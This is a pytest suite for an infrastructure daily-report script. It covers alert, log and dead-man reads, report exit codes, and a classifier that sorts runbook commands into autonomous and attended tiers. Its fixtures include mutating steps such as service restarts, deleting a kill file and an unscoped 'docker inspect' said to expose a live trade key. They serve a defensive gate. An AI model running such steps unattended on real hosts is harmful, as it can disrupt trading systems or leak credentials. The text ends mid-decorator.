"""TDD for `infra/scripts/ops_daily.py` — the daily pass's instrument — and for its CLI entry point
`infra/scripts/ops-daily.py`, which `tests/test_scripts_have_tests.py` maps to this file as well.

A canned source reply here — an API body, an ssh answer, a file under `fixtures/` — is shaped to what the
live source returns, never to what the parser expects."""

from __future__ import annotations

import contextlib
import dataclasses
import hashlib
import http.client
import importlib.util
import inspect
import io
import json
import os
import re
import string
import subprocess
import sys
import urllib.error
import urllib.parse
from collections import Counter
from datetime import date, datetime, timedelta, timezone
from pathlib import Path

import pytest
import yaml

from tests.rolling_fixtures import SEAM, line_bytes, write_chain

_SCRIPT = Path(__file__).resolve().parents[1] / "infra" / "scripts" / "ops_daily.py"
_spec = importlib.util.spec_from_file_location("ops_daily", _SCRIPT)
ops_daily = importlib.util.module_from_spec(_spec)
sys.modules["ops_daily"] = ops_daily
_spec.loader.exec_module(ops_daily)
_fleet_spec = importlib.util.spec_from_file_location("host_run_sh", _SCRIPT.with_name("host_run_sh.py"))
host_run_sh = importlib.util.module_from_spec(_fleet_spec)
sys.modules["host_run_sh"] = host_run_sh
_fleet_spec.loader.exec_module(host_run_sh)

NOW = datetime(2026, 8, 29, 12, 0, tzinfo=timezone.utc)
DAY = timedelta(hours=24)


# --- the soak stubs: the payload builders and the refusing runner, shared with `test_ops_daily_soak.py` --------


_SOAK_METRICS = ("gross", "net", "active_frac", "turnover", "hhi", "governor_engagement", "cap_breach")


_SOAK_NOW = datetime(2026, 9, 19, 14, 0, tzinfo=timezone.utc)


def _soak_payload(
    *,
    void=(),
    outside=("governor_engagement",),
    both=(),
    indeterminate=(),
    undiscriminating=(),
    no_dual=(),
    self_test=(True, True, True),
    ended=None,
    window_bound="journal",
):
    """The fields `read_soak_verdict` reduces, shaped as `soak-check --json` writes them. `outside` calls a
    metric on the secondary null alone, `both` on both, `indeterminate` is the fourth reconciled label -- the
    two nulls discriminated and disagreed -- which counts toward `n_metrics` and never toward `n_outside`,
    `undiscriminating` is a metric no band could judge, which the panel drops from `n_metrics` altogether, and
    `no_dual` writes a `None` dual, which is what a metric judged under one null alone carries. The panel's
    outside count is derived from the verdicts, and its metric and indeterminate counts from the lists, so a
    case that names one metric in two lists states a count its own verdicts contradict."""
    verdicts = {}
    for metric in _SOAK_METRICS:
        if metric in undiscriminating:
            label = primary = secondary = "n/a"
        elif metric in indeterminate:
            label, primary, secondary = "indeterminate (instrument-fragile)", "consistent", "inconsistent"
        else:
            label = "inconsistent" if metric in outside or metric in both else "consistent"
            primary = "inconsistent" if metric in both else ("n/a" if metric in outside else "consistent")
            secondary = label
        dual = None if metric in no_dual else {"primary": primary, "secondary": secondary, "verdict": label}
        verdicts[metric] = {"verdict": label, "dual": dual}
    n_indeterminate = len(indeterminate)
    n_metrics = len(_SOAK_METRICS) - len(undiscriminating)
    n_outside = sum(1 for row in verdicts.values() if row["verdict"] == "inconsistent")
    return {
        "void_reasons": list(void),
        "self_test": {
            "instrument_ok": self_test[0],
            "identity_ok": self_test[1],
            "reconcile_ok": self_test[2],
            # Derived, never a fourth argument: `void` is true of a flag that RAN and failed, and `None`
            # (skipped) never voids -- a payload where the two disagreed would test nothing real.
            "void": any(flag is False for flag in self_test),
            "messages": [],
        },
        "panel": {
            "n_outside": n_outside,
            "n_metrics": n_metrics,
            "n_indeterminate": n_indeterminate,
            "line": f"{n_outside} of {n_metrics} outside band (~{n_metrics * 0.1:.1f} expected by chance at 90%)",
            "indeterminate_line": (
                f"{n_indeterminate} of {n_metrics} indeterminate -- the verdict depends on how the null was constructed"
                if n_indeterminate
                else ""
            ),
        },
        "provenance": {
            "L": 424,
            "last_cycle_ts": (ended or _SOAK_NOW - timedelta(hours=6)).isoformat(),
            "window_bound": window_bound,
        },
        "gating_verdicts": verdicts,
        "realized_no_book_bars": 0,
        "realized_total_bars": 424,
    }


def _a_current_soak_payload(**kw):
    """A payload whose window ends six hours before the REAL clock: `main` reads that clock, so a case that
    drives the report cannot use the fixed one."""
    return _soak_payload(ended=datetime.now(timezone.utc) - timedelta(hours=6), **kw)


def _soak_answering(payload):
    return lambda journal_dir: payload


@pytest.fixture(autouse=True)
def statements_off_the_mount(monkeypatch, tmp_path):
    """Under a parent that lists one entry, which the mount check reads as mounted."""
    root = tmp_path / "mnt" / "kraken-statements"
    (root.parent / "kraken-trades").mkdir(parents=True)
    monkeypatch.setattr(ops_daily, "STATEMENTS", root)
    return root


@pytest.fixture(autouse=True)
def live_soak_run(monkeypatch):
    """Every test in this file, and in `tests/test_ops_daily_soak.py` which imports it, gets a refusing
    `soak_run`: a test that drives `main(["report"])` and forgets to stub it then fails loudly here instead
    of starting a real `soak-check` against the production journal mount from inside the suite. The cases
    that drive the runner itself take this fixture's value, which is the real one -- `monkeypatch` has
    already replaced the module attribute by the time they run."""
    real = ops_daily.soak_run

    def refuse(journal_dir):
        raise AssertionError(f"soak_run reached the live runner with {journal_dir} -- this test must stub it")

    monkeypatch.setattr(ops_daily, "soak_run", refuse)
    return real


@pytest.fixture(autouse=True)
def passing_rolling_head(monkeypatch):
    """Every test in this file, and in `tests/test_ops_daily_soak.py` which imports it, reads an ok rolling head, so a
    case driving `main(["report"])` keeps its exit code with no hub mounted. The reader's own cases take this fixture's
    value, which is the real reader."""
    real = ops_daily.read_rolling_head

    def passing(*, now, root, tape_root):
        return ops_daily.Check(ops_daily.ROLLING_CHECK, str(root), ok=True, value="head stubbed by the suite")

    monkeypatch.setattr(ops_daily, "read_rolling_head", passing)
    return real


def _canned(*payloads):
    """An opener answering each request in turn, then repeating the last."""
    queue = list(payloads)

    @contextlib.contextmanager
    def opener(request, timeout=None):
        payload = queue.pop(0) if len(queue) > 1 else queue[0]
        yield io.BytesIO(json.dumps(payload).encode())

    return opener


def _recording(*payloads):
    """`_canned`, but it keeps the URLs it was asked for, so a test can assert the endpoint built."""
    urls: list[str] = []
    queue = list(payloads)

    @contextlib.contextmanager
    def opener(request, timeout=None):
        urls.append(request.full_url if hasattr(request, "full_url") else str(request))
        payload = queue.pop(0) if len(queue) > 1 else queue[0]
        yield io.BytesIO(json.dumps(payload).encode())

    opener.urls = urls
    return opener


def _raises(exc):
    @contextlib.contextmanager
    def opener(request, timeout=None):
        raise exc
        yield  # pragma: no cover

    return opener


def _rules(*rules):
    return {"data": {"groups": [{"name": "zcrypto-capture", "rules": list(rules)}]}}


_EMPTY_HISTORY = {"data": {"values": []}}


def test_the_rules_read_pairs_every_firing_instance_with_its_runbook_link():
    payload = _rules(
        {
            "name": "Capture · stream silent",
            "uid": "zcrypto-capture-stream-silent",
            "state": "firing",
            "labels": {"severity": "critical"},
            "annotations": {"summary": "one stream stopped. Runbook: infra/runbooks/capture.md#zcrypto-capture-stream-silent"},
            "alerts": [
                {"state": "Alerting", "activeAt": "2026-08-29T10:00:00Z", "labels": {"host": "zcrypto", "system": "maintenance"}},
                {
                    "state": "Alerting",
                    "activeAt": "2026-08-29T10:02:00Z",
                    "labels": {"host": "zcrypto-red", "system": "maintenance"},
                },
                {"state": "Alerting", "activeAt": "2026-08-29T10:04:00Z", "labels": {"host": "zcrypto-red", "system": "post_only"}},
            ],
        },
        {
            "name": "Capture · venue not online",
            "uid": "zcrypto-capture-venue-not-online",
            "state": "inactive",
            "labels": {"severity": "warning"},
            "annotations": {},
            "alerts": [],
        },
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert [a.uid for a in read.firing_now] == ["zcrypto-capture-stream-silent"]
    assert read.firing_now[0].runbook == "infra/runbooks/capture.md#zcrypto-capture-stream-silent"
    assert read.unreadable is None
    # One Alert per RULE carrying every host with a firing instance, deduped: the venue rules group
    # `by (host, system)`, and the silence the runbook prescribes is created and deleted PER HOST, so
    # a reader who cannot enumerate the hosts cannot discharge that obligation.
    assert read.firing_now[0].hosts == ("zcrypto", "zcrypto-red")
    assert read.firing_now[0].active_at == "2026-08-29T10:00:00Z"


def test_the_rules_read_lists_every_rule_whose_health_is_not_ok():
    """A rule Grafana could not evaluate pages nothing -- `execErrState: OK` makes that deliberate --
    so the daily pass lists every rule whose `health` is set and not `ok`, with the error Grafana
    attached; a rule carrying no `health` field and no `(Error)` instance is not a finding."""
    payload = _rules(
        {
            "name": "Capture · all streams silent",
            "uid": "zcrypto-capture-all-streams-silent",
            "state": "inactive",
            "health": "error",
            "lastError": "parse error at char 12: unexpected identifier",
            "annotations": {},
            "alerts": [],
        },
        {
            "name": "Capture · stream silent",
            "uid": "zcrypto-capture-stream-silent",
            "state": "inactive",
            "health": "ok",
            "annotations": {},
            "alerts": [],
        },
        {"name": "Ops · no health field", "uid": "zcrypto-ops-shape", "state": "inactive", "annotations": {}, "alerts": []},
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert read.unhealthy == [
        ops_daily.RuleHealth(
            "zcrypto-capture-all-streams-silent",
            "Capture · all streams silent",
            "error",
            "parse error at char 12: unexpected identifier",
        )
    ]
    assert read.unreadable is None


def test_a_rule_set_that_is_all_ok_lists_nothing_unhealthy():
    payload = _rules(
        {"name": "a", "uid": "zcrypto-a", "state": "inactive", "health": "ok", "annotations": {}, "alerts": []},
        {"name": "b", "uid": "zcrypto-b", "state": "firing", "health": "ok", "annotations": {}, "alerts": [{"state": "Alerting"}]},
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert read.unhealthy == []


def test_the_rules_read_lists_a_rule_whose_instances_carry_the_error_reason_while_its_health_reads_ok():
    """An `(Error)` reason on an instance is unhealthy even where the rule's own `health` reads `ok`:
    by ngalert's source that suffix is all `execErrState: OK` leaves of a failed evaluation (T0167's
    read-back saw the shape live, not the mapping). A NoData or MissingSeries reason is not one."""
    payload = _rules(
        {
            "name": "Capture · all streams silent",
            "uid": "zcrypto-capture-all-streams-silent",
            "state": "inactive",
            "health": "ok",
            "annotations": {},
            "alerts": [{"state": "Normal (Error)", "labels": {"host": "zcrypto"}}],
        },
        {
            "name": "Ops · compound reason",
            "uid": "zcrypto-ops-compound",
            "state": "firing",
            "health": "ok",
            "annotations": {},
            "alerts": [{"state": "Alerting (Error, KeepLast)"}],
        },
        {
            "name": "Engine · cycle stale",
            "uid": "zcrypto-engine-cycle-stale",
            "state": "firing",
            "health": "ok",
            "annotations": {},
            "alerts": [{"state": "Normal (NoData)"}, {"state": "Alerting (NoData)"}, {"state": "Normal (MissingSeries)"}],
        },
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert [(r.uid, r.health, r.last_error) for r in read.unhealthy] == [
        ("zcrypto-capture-all-streams-silent", "Normal (Error)", ""),
        ("zcrypto-ops-compound", "Alerting (Error, KeepLast)", ""),
    ]


def test_an_unhealthy_rule_is_attention_and_named_in_the_report():
    """A rule that has stopped evaluating is not an all-clear, whatever else the pass saw."""
    sick = ops_daily.RuleHealth("zcrypto-capture-all-streams-silent", "Capture · all streams silent", "error", "parse error")
    report = _report(alerts=ops_daily.AlertsRead(unhealthy=[sick]))
    assert report.exit_code == 1
    md = report.markdown()
    assert "## Rules not evaluating" in md
    assert "`zcrypto-capture-all-streams-silent`" in md and "parse error" in md
    assert "1 rule not evaluating" in report.journal_paragraph()


def test_a_rule_without_a_uid_is_a_finding_never_a_silently_dropped_rule():
    """The uid is how a fired alert reaches its runbook; a shape change that drops it must not read
    as a quiet fleet."""
    payload = _rules({"name": "no uid here", "state": "firing", "labels": {}, "annotations": {}, "alerts": []})
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload))
    assert read.firing_now == []
    assert read.unreadable and "uid" in read.unreadable


def test_a_history_chunk_at_the_page_limit_is_a_finding_not_a_silent_truncation():
    """A chunk returning AT the limit may have dropped transitions, and a report that shows the
    survivors reads as a quiet day."""
    at_limit = {"data": {"values": [["x"] * ops_daily.HISTORY_PAGE_LIMIT]}}
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(_rules(), at_limit))
    assert read.unreadable and "page limit" in read.unreadable


def test_an_unreachable_grafana_is_reported_never_read_as_nothing_firing():
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_raises(urllib.error.URLError("down")))
    assert read.firing_now == [] and read.fired_in_window == []
    assert read.unreadable and "down" in read.unreadable


@pytest.mark.parametrize("uid,expected", sorted(ops_daily._UID_HOST.items()))
def test_the_host_is_recovered_from_the_uid_when_the_firing_instance_carries_no_host_label(uid, expected):
    payload = _rules(
        {
            "name": "Alloy dark",
            "uid": uid,
            "state": "firing",
            "labels": {"severity": "critical"},
            "annotations": {},
            "alerts": [{"state": "Alerting", "activeAt": "2026-08-29T10:00:00Z", "labels": {"severity": "critical"}}],
        }
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert read.firing_now[0].hosts == (expected,)


_THRESHOLD_PASSES = {"gt": lambda value, bar: value > bar, "lt": lambda value, bar: value < bar}


def _the_expr_can_fire_with_no_host_label(rule: dict, exprs: list[str]) -> bool:
    if all(re.match(r"\s*(?:max|min|count|sum|avg)\s*\(", e) and not re.search(r"\bby\s*\(", e) for e in exprs):
        return True
    # A `vector(N)` fallback's sample carries no label and fires wherever the rule's threshold passes N;
    # a math node changes the value the threshold sees, so a rule carrying one is owed unjudged.
    fallbacks = [float(n) for e in exprs for n in re.findall(r"\bor\s+(?:on\s*\(\s*\)\s*)?vector\s*\(\s*(-?[\d.]+)\s*\)", e)]
    if not fallbacks:
        return False
    models = {q["refId"]: q.get("model") or {} for q in rule["data"]}
    if any(model.get("type") == "math" for model in models.values()):
        return True
    evaluators = [c["evaluator"] for c in models[rule["condition"]]["conditions"]]
    return any(_THRESHOLD_PASSES[ev["type"]](n, ev["params"][0]) for ev in evaluators for n in fallbacks)


def test_the_uid_map_is_every_rule_that_pins_one_host_and_can_fire_with_no_host_label():
    rules = yaml.safe_load((Path(__file__).resolve().parents[1] / "infra/grafana/alerts.yaml").read_text())["rules"]
    owed, reasons = {}, set()
    for rule in rules:
        exprs = [q["model"]["expr"] for q in rule["data"] if (q.get("model") or {}).get("expr")]
        matchers = [m for expr in exprs for m in re.findall(r'\bhost\s*(=~|!=|!~|=)\s*"([^"]*)"', expr)]
        hosts = {value for op, value in matchers if op == "="}
        # A host matcher other than `=` can reach hosts the literal does not name, and a uid names one host.
        if not exprs or len(hosts) != 1 or any(op != "=" for op, _ in matchers):
            continue
        # A NoData or error firing can arrive on an instance with no series behind it, so with no `host`
        # whatever the expr keeps, and the rules read admits both: `Alerting (NoData)`, `Alerting (Error)`.
        why = {state for state in ("noDataState", "execErrState") if rule.get(state) == "Alerting"}
        if _the_expr_can_fire_with_no_host_label(rule, exprs):
            why.add("expr")
        if why:
            owed[rule["uid"]] = hosts.pop()
            reasons |= {(reason, rule["uid"]) for reason in why}
    witnesses = {
        ("expr", "zcrypto-alloy-dark-ops"),
        ("expr", "zcrypto-capture-log-dead-primary"),
        ("noDataState", "zcrypto-engine-cycle-stale"),
        ("execErrState", "zcrypto-engine-cycle-failed"),
    }
    assert witnesses <= reasons, sorted(witnesses - reasons)
    assert owed == ops_daily._UID_HOST


def test_an_instance_host_label_wins_over_the_uid_map():
    payload = _rules(
        {
            "name": "Alloy dark",
            "uid": "zcrypto-alloy-dark-ops",
            "state": "firing",
            "labels": {"severity": "critical"},
            "annotations": {},
            "alerts": [{"state": "Alerting", "activeAt": "2026-08-29T10:00:00Z", "labels": {"host": "nas"}}],
        }
    )
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=_canned(payload, _EMPTY_HISTORY))
    assert read.firing_now[0].hosts == ("nas",)


# --- Task 12 (spec 00104): the log plane -------------------------------------------------------------------


def test_the_loki_uid_defaults_to_the_named_datasource_and_is_overridable():
    """A lookup BY TYPE is the T0034 defect: a stack can ship several Loki datasources, and
    'the first of each type' silently repointed every rule once."""
    assert ops_daily.loki_ds_uid({}) == "grafanacloud-logs"
    assert ops_daily.loki_ds_uid({"GRAFANA_LOKI_DS_UID": "other-loki"}) == "other-loki"


def test_the_log_counts_come_back_by_host_container_and_level():
    payload = {
        "data": {
            "result": [
                {"metric": {"host": "zcrypto", "container": "capture", "level": "ERROR"}, "value": [1, "3"]},
                {"metric": {"host": "ops", "container": "alloy", "level": "WARNING"}, "value": [1, "11"]},
            ]
        }
    }
    read = ops_daily.read_logs("tok", window=DAY, opener=_canned(payload))
    assert (read.counts[0].host, read.counts[0].level, read.counts[0].count) == ("ops", "WARNING", 11)
    assert read.unreadable is None


def test_an_unreachable_loki_is_reported_never_read_as_no_errors():
    read = ops_daily.read_logs("tok", window=DAY, opener=_raises(urllib.error.HTTPError("u", 502, "bad gateway", {}, None)))
    assert read.counts == [] and read.unreadable and "502" in read.unreadable


# --- Task 13 (spec 00104): the dead-men, the fleet verdict, the window's deploys ----------------------------


def test_the_deadmen_are_read_both_through_grafana_and_directly(monkeypatch):
    """The direct read is the domain's whole point: it must answer while Grafana is dark."""
    monkeypatch.setattr(ops_daily, "_readonly_key", lambda: "hcr_fake")
    prom = {"data": {"result": [{"metric": {}, "value": [1, "0"]}]}}
    direct = {"checks": [{"name": "zcrypto-engine-shadow", "status": "up"}]}
    read = ops_daily.read_deadmen("tok", opener=_canned(prom, direct))
    assert read.via_prometheus == 0.0
    assert [c["name"] for c in read.via_healthchecks] == ["zcrypto-engine-shadow"]
    assert read.unreadable is None


def test_a_missing_readonly_key_is_named_never_silently_skipped(monkeypatch):
    monkeypatch.setattr(ops_daily, "_readonly_key", lambda: None)
    read = ops_daily.read_deadmen("tok", opener=_canned({"data": {"result": []}}))
    assert read.unreadable and "hc_readonly_api_key" in read.unreadable, read.unreadable
    assert "group_vars/observed/vault.yml" in read.unreadable, read.unreadable


_HC_DEFAULTS = Path(__file__).resolve().parents[1] / "infra/ansible/roles/hc/defaults/main.yml"


def test_the_direct_read_is_the_services_checks_listing_on_the_hc_roles_hostname():
    url = urllib.parse.urlsplit(ops_daily.DEADMAN_API)
    assert (url.scheme, url.path) == ("https", "/api/v3/checks/"), ops_daily.DEADMAN_API
    assert url.hostname == yaml.safe_load(_HC_DEFAULTS.read_text())["hc_hostname"], ops_daily.DEADMAN_API


def test_the_read_only_key_is_read_from_the_observed_vault(monkeypatch):
    seen = []
    monkeypatch.setattr(
        ops_daily.grafana_auth,
        "vault_var",
        lambda name, vault_file=ops_daily.grafana_auth.VAULT_FILE: seen.append((name, vault_file)) or "hcr_fake",
    )
    assert ops_daily._readonly_key() == "hcr_fake"
    assert seen == [("hc_readonly_api_key", "group_vars/observed/vault.yml")]


def test_the_direct_read_presents_the_read_only_key_to_the_service(monkeypatch):
    monkeypatch.setattr(ops_daily, "_readonly_key", lambda: "hcr_fake")
    requests = []

    @contextlib.contextmanager
    def opener(request, timeout=None):
        requests.append(request)
        body = {"checks": []} if request.full_url == ops_daily.DEADMAN_API else {"data": {"result": []}}
        yield io.BytesIO(json.dumps(body).encode())

    ops_daily.read_deadmen("tok", opener=opener)
    direct = [r for r in requests if r.full_url == ops_daily.DEADMAN_API]
    assert len(direct) == 1, [r.full_url for r in requests]
    assert direct[0].get_header("X-api-key") == "hcr_fake"


def test_an_unreachable_service_is_named_as_the_dead_man_service(monkeypatch):
    monkeypatch.setattr(ops_daily, "_readonly_key", lambda: "hcr_fake")
    prom = {"data": {"result": [{"metric": {}, "value": [1, "0"]}]}}
    answers = iter([prom])

    @contextlib.contextmanager
    def opener(request, timeout=None):
        if request.full_url == ops_daily.DEADMAN_API:
            raise urllib.error.URLError("refused")
        yield io.BytesIO(json.dumps(next(answers)).encode())

    read = ops_daily.read_deadmen("tok", opener=opener)
    assert read.unreadable and "the dead-man service could not be read directly" in read.unreadable, read.unreadable
    assert "healthchecks.io" not in read.unreadable, read.unreadable


def test_no_series_is_a_verdict_failure_never_a_pass():
    """`ops-postverify.sh`'s rule, carried into the fleet checks: an empty query is not a zero."""
    checks = ops_daily.read_verdict("tok", opener=_canned({"data": {"result": []}}))
    assert checks and all(not c.ok for c in checks)
    assert all(c.value == "(no series)" for c in checks)


@pytest.mark.parametrize(("value", "ok"), [("1", True), ("0", False)])
def test_a_value_bearing_check_is_judged_on_its_VALUE_never_on_the_series_existing(value, ok):
    """A value-bearing check is judged on its VALUE: `up` is 0, not absent, when Alloy runs and the
    app it scrapes is dead, so a presence-only check would print PASS beside the one value this
    check exists to catch."""
    payload = {"data": {"result": [{"metric": {}, "value": [1, value]}]}}
    up = next(c for c in ops_daily.read_verdict("tok", opener=_canned(payload)) if c.name == "capture primary up")
    assert up.ok is ok
    assert up.value == value


def test_an_out_of_bound_age_fails_rather_than_reporting_its_number_as_a_pass():
    """A check whose name does not end `present` carries the bound of the rule that owns it, so the
    pass cannot print PASS beside a value the fleet is already paging on."""
    payload = {"data": {"result": [{"metric": {}, "value": [1, "99999"]}]}}
    age = next(c for c in ops_daily.read_verdict("tok", opener=_canned(payload)) if c.name == "engine cycle age")
    assert not age.ok
    assert age.value == "99999"


def test_the_deploy_window_holds_only_lines_inside_it(tmp_path):
    log = tmp_path / "deploy-log.jsonl"
    log.write_text(
        '{"ts": "2026-08-29T11:00:00Z", "playbook": "site.yml", "limit": "ops"}\n'
        '{"ts": "2026-08-20T11:00:00Z", "playbook": "site.yml", "limit": "nas"}\n'
        "\n"
        "not json\n"
    )
    lines = ops_daily.read_deploys(DAY, now=NOW, path=log)
    assert [d["limit"] for d in lines] == ["ops"]


def test_the_deploy_log_is_the_main_checkouts_where_a_worktree_runs_the_pass(tmp_path, monkeypatch):
    main, worktree, plain = tmp_path / "main", tmp_path / "wt", tmp_path / "plain"
    main.mkdir()
    plain.mkdir()

    def git(*args):
        subprocess.run(["git", *args], cwd=main, check=True, capture_output=True, text=True)

    git("init", "-q", "-b", "develop")
    git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "root")
    git("worktree", "add", "-q", "--detach", str(worktree))
    scripts = worktree / "infra/scripts"
    scripts.mkdir(parents=True)
    for name in ("ops_daily.py", "grafana_auth.py"):
        (scripts / name).write_bytes((ops_daily.REPO_ROOT / "infra/scripts" / name).read_bytes())
    monkeypatch.setitem(sys.modules, "grafana_auth", sys.modules["grafana_auth"])
    spec = importlib.util.spec_from_file_location("ops_daily_in_a_worktree", scripts / "ops_daily.py")
    in_worktree = importlib.util.module_from_spec(spec)
    monkeypatch.setitem(sys.modules, "ops_daily_in_a_worktree", in_worktree)
    spec.loader.exec_module(in_worktree)

    assert ops_daily.main_checkout(worktree) == main.resolve()
    assert ops_daily.main_checkout(main) == main.resolve()
    assert ops_daily.main_checkout(plain) == plain
    assert in_worktree.DEPLOY_LOG == main.resolve() / "docs/reference/deploy-log.jsonl"

    separate, store = tmp_path / "separate", main / "store"
    store.mkdir()
    subprocess.run(
        ["git", "init", "-q", "--separate-git-dir", str(store / "repo.git"), str(separate)], check=True, capture_output=True
    )
    assert ops_daily.main_checkout(separate) == separate


# --- Task 14 (spec 00104): the report, the exit codes -------------------------------------------------------


def _report(**kw):
    base = dict(
        alerts=ops_daily.AlertsRead(),
        logs=ops_daily.LogsRead(),
        deadmen=ops_daily.DeadmenRead(via_prometheus=0.0, via_healthchecks=[{"name": "x"}]),
        verdict=[ops_daily.Check("capture primary up", "up{...}", ok=True, value="1")],
        deploys=[],
        reminders=ops_daily.RemindersRead(),
        now=NOW,
    )
    return ops_daily.build_report(**{**base, **kw})


def test_an_all_clear_report_exits_zero():
    r = _report()
    assert r.exit_code == 0 and r.verdict_word == "all-clear"


def test_anything_fired_exits_one():
    firing = ops_daily.AlertsRead(firing_now=[ops_daily.Alert("u", "t", "firing", None, None, ("ops",))])
    assert _report(alerts=firing).exit_code == 1


def test_a_failed_fleet_check_exits_one():
    failed = [ops_daily.Check("capture primary up", "up{...}", ok=False, value="(no series)")]
    assert _report(verdict=failed).exit_code == 1


def test_a_source_the_instrument_could_not_read_exits_two_and_names_it():
    """A source it cannot reach is a finding ABOUT that source, never a silent gap."""
    r = _report(alerts=ops_daily.AlertsRead(unreadable="rules API 502"))
    assert r.exit_code == 2 and "rules API 502" in r.markdown()


def test_unreadable_outranks_fired_so_a_partial_read_is_never_reported_as_attention_only():
    firing = ops_daily.AlertsRead(
        firing_now=[ops_daily.Alert("u", "t", "firing", None, None, ("ops",))], unreadable="history truncated"
    )
    assert _report(alerts=firing).exit_code == 2


def test_the_journal_paragraph_carries_every_labelled_clause():
    para = _report().journal_paragraph()
    for clause in ("window", "alerts", "checks", "logs", "dead-men", "deploys", "reminders", "actions", "follow-ups"):
        assert clause in para, f"missing clause: {clause}"


def test_the_journal_paragraph_carries_each_failing_checks_value_or_its_read_error():
    verdict = [
        ops_daily.Check("capture primary up", "up{...}", ok=True, value="1"),
        ops_daily.Check("engine cycle age", "time() - ...", ok=False, value="17012.4"),
        ops_daily.Check(
            ops_daily.UPGRADE_CHECK,
            "infra/scripts/host-run.sh ...",
            ok=False,
            value="unreadable: time data '' does not match format",
        ),
    ]
    para = _report(verdict=verdict).journal_paragraph()
    assert (
        f"· checks engine cycle age (17012.4), {ops_daily.UPGRADE_CHECK} (unreadable: time data '' does not match format) ·" in para
    ), para


def test_a_failing_soak_row_is_named_once_in_the_checks_clause_and_carried_whole_in_its_own():
    soak = ops_daily.Check(ops_daily.SOAK_CHECK, ops_daily.SOAK_EXPR, ok=False, value="void: cap-breach inconsistent")
    para = _report(verdict=[soak]).journal_paragraph()
    assert f"· checks {ops_daily.SOAK_CHECK} · soak void: cap-breach inconsistent ·" in para, para


def test_the_cli_refuses_an_unknown_subcommand():
    assert ops_daily.main([]) == 2
    assert ops_daily.main(["frobnicate"]) == 2


# --- Task 15b (spec 00104): the tier classifier -------------------------------------------------------------


def _identity(host, operands):
    """The resolver mode under which the spelled path IS the resolved one, so every test taking it
    measures the shape tables and the safe-root spelling alone."""
    return list(operands)


# infra/runbooks/observability.md, the alloy-dark section -- one body serving nas, ops AND both
# capture hosts, which is why the host is an argument and not read out of the step.
_ALLOY_RESTART = "Restart it — safe, and the usual fix: `sudo docker restart grafana-alloy`."


@pytest.mark.parametrize(
    "host,expected",
    [
        ("ops", ops_daily.Tier.AUTONOMOUS),
        ("nas", ops_daily.Tier.AUTONOMOUS),
        ("zcrypto", ops_daily.Tier.PREPARED),
        ("zcrypto-red", ops_daily.Tier.PREPARED),
        (None, ops_daily.Tier.PREPARED),
    ],
)
def test_the_same_step_is_routine_on_ops_and_attended_on_the_capture_pair(host, expected):
    """Identical text; only the host differs. A classifier reading the text alone must get one of
    these wrong, and the wrong one restarts Alloy on the capture primary unattended."""
    assert ops_daily.classify_action(_ALLOY_RESTART, host=host, resolve=_identity) is expected


@pytest.mark.parametrize(
    "text",
    [
        'Read the ladder: `sudo docker logs zcrypto-capture 2>&1 | grep -E "checksum desync"`.',
        "`uv run python infra/scripts/grafana-query.py 'zcrypto_capture_book_desynced'`",
        "**Engine-side**: `sudo docker inspect --format '{{.State.Status}} {{.RestartCount}}' zcrypto-engine`",
        "**Prove the prune ring is alive**: `systemctl list-timers 'zcrypto-*'` and `journalctl -u zcrypto-capture-prune -n 3 --no-pager`",
        "Read the engine's gate: `sudo docker exec zcrypto-engine zcrypto engine exec-status`.",
        "`sudo docker logs zcrypto-capture --since 1h 2>&1 | tail -50`",
        "`df -h /` then `sudo du -xsh /var/lib/zcrypto-capture/* | sort -h`",
        "`df --output=target /var/lib/zcrypto-capture | tail -n 1`",
    ],
)
def test_a_read_only_step_is_autonomous_even_naming_a_protected_object(text):
    """A read-only step is AUTONOMOUS even when it names a protected object: a classifier keyed on
    the two commonest read verbs would prepare every other logs, grep and journalctl step."""
    assert ops_daily.classify_action(text, host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "text",
    [
        "On the named host: `sudo systemctl restart zcrypto-capture`.",
        "Stop the daemon, then read its logs: `sudo systemctl stop zcrypto-capture`.",
        "Restart the engine: `sudo systemctl restart zcrypto-engine`.",
        "Clear the kill file: `sudo rm /var/lib/zcrypto-engine/exec/kill`.",
        "Push the rules: `bash infra/scripts/grafana-push.sh`.",
        "Converge: `infra/ansible/scripts/converge.sh site.yml --limit zcrypto-red`.",
        "**The systemd journal**: `sudo journalctl --vacuum-size=200M`.",
        "`sudo docker exec zcrypto-engine zcrypto engine cycle --at 2026-08-29T12:00:00+00:00 --replace`",
        # ONE span, so the docker-exec payload is what decides: a two-span fixture would fail on the
        # `ssh nas` span instead and pass for the wrong reason.
        "`sudo /usr/local/bin/docker exec zcrypto-archive-pull rm /tmp/gate-cache.json`",
        "`ssh nas`, then `sudo /usr/local/bin/docker exec zcrypto-archive-pull rm /tmp/gate-cache.json`",
        "`sudo docker inspect zcrypto-engine`",
    ],
)
def test_a_mutating_or_unscoped_step_is_prepared_on_any_host(text):
    """The dangerous half, pinned by name. The last case is an UNSCOPED inspect: it prints the
    container's environment, which on the engine host is the live trade key."""
    assert ops_daily.classify_action(text, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_a_bare_command_with_no_backticks_is_judged_as_one_command():
    """The skill passes the command bare, so a text carrying no backtick span is judged as one
    command rather than refused for want of a span."""
    assert (
        ops_daily.classify_action("sudo docker logs zcrypto-capture --since 1h", host="zcrypto", resolve=_identity)
        is ops_daily.Tier.AUTONOMOUS
    )


_OPS_NODE_CENSUSES = (
    "sudo du -xh -d 2 / 2>/dev/null | sort -h | tail -25",
    "sudo du --inodes -x -d 2 /tmp 2>/dev/null | sort -n | tail -20",
)


@pytest.mark.parametrize("cmd", _OPS_NODE_CENSUSES)
